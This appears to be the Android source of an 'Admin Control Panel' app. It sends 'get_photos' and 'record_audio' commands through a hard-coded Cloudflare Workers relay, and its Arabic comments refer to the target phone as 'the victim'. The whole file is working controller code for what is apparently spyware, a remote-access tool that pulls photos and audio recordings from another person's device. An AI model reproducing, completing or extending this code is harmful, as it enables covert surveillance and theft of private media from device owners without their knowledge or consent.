package com.example.myapp;

import android.os.Bundle;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;

import java.io.IOException;
import java.util.concurrent.TimeUnit;

import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;

public class MainActivity extends AppCompatActivity {
    private static final String WORKER_URL = "https://myproxy.gamemarkos101.workers.dev";
    private OkHttpClient client = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .build();

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setPadding(50, 100, 50, 50);
        layout.setBackgroundColor(android.graphics.Color.parseColor("#1E1E2C"));

        TextView title = new TextView(this);
        title.setText("Admin Control Panel");
        title.setTextSize(24);
        title.setTextColor(android.graphics.Color.WHITE);
        title.setGravity(android.view.Gravity.CENTER);
        title.setPadding(0, 0, 0, 40);
        layout.addView(title);

        TextView status = new TextView(this);
        status.setText("Connected Devices: 1 (Current Device)");
        status.setTextSize(14);
        status.setTextColor(android.graphics.Color.LTGRAY);
        status.setGravity(android.view.Gravity.CENTER);
        status.setPadding(0, 0, 0, 30);
        layout.addView(status);

        // زر سحب الصور
        Button btnPhotos = new Button(this);
        btnPhotos.setText("Get Photos");
        btnPhotos.setBackgroundColor(android.graphics.Color.parseColor("#4CAF50"));
        btnPhotos.setTextColor(android.graphics.Color.WHITE);
        btnPhotos.setOnClickListener(v -> sendCommand("get_photos"));
        layout.addView(btnPhotos);

        // زر تسجيل الصوت
        Button btnAudio = new Button(this);
        btnAudio.setText("Record Audio");
        btnAudio.setBackgroundColor(android.graphics.Color.parseColor("#FF9800"));
        btnAudio.setTextColor(android.graphics.Color.WHITE);
        btnAudio.setOnClickListener(v -> sendCommand("record_audio"));
        layout.addView(btnAudio);

        // زر سحب الفيديوهات (لسا ما منفذينه في الضحية، بس نضيف الزر)
        Button btnVideos = new Button(this);
        btnVideos.setText("Get Videos (Coming Soon)");
        btnVideos.setEnabled(false);
        btnVideos.setTextColor(android.graphics.Color.GRAY);
        layout.addView(btnVideos);

        setContentView(layout);
    }

    private void sendCommand(String cmd) {
        new Thread(() -> {
            try {
                String url = WORKER_URL + "/set_command?cmd=" + cmd;
                Request request = new Request.Builder().url(url).build();
                Response response = client.newCall(request).execute();
                
                if (response.isSuccessful()) {
                    runOnUiThread(() -> Toast.makeText(this, "Command sent: " + cmd, Toast.LENGTH_SHORT).show());
                } else {
                    runOnUiThread(() -> Toast.makeText(this, "Failed to send command", Toast.LENGTH_SHORT).show());
                }
            } catch (IOException e) {
                e.printStackTrace();
                runOnUiThread(() -> Toast.makeText(this, "Network error: " + e.getMessage(), Toast.LENGTH_SHORT).show());
            }
        }).start();
    }
}
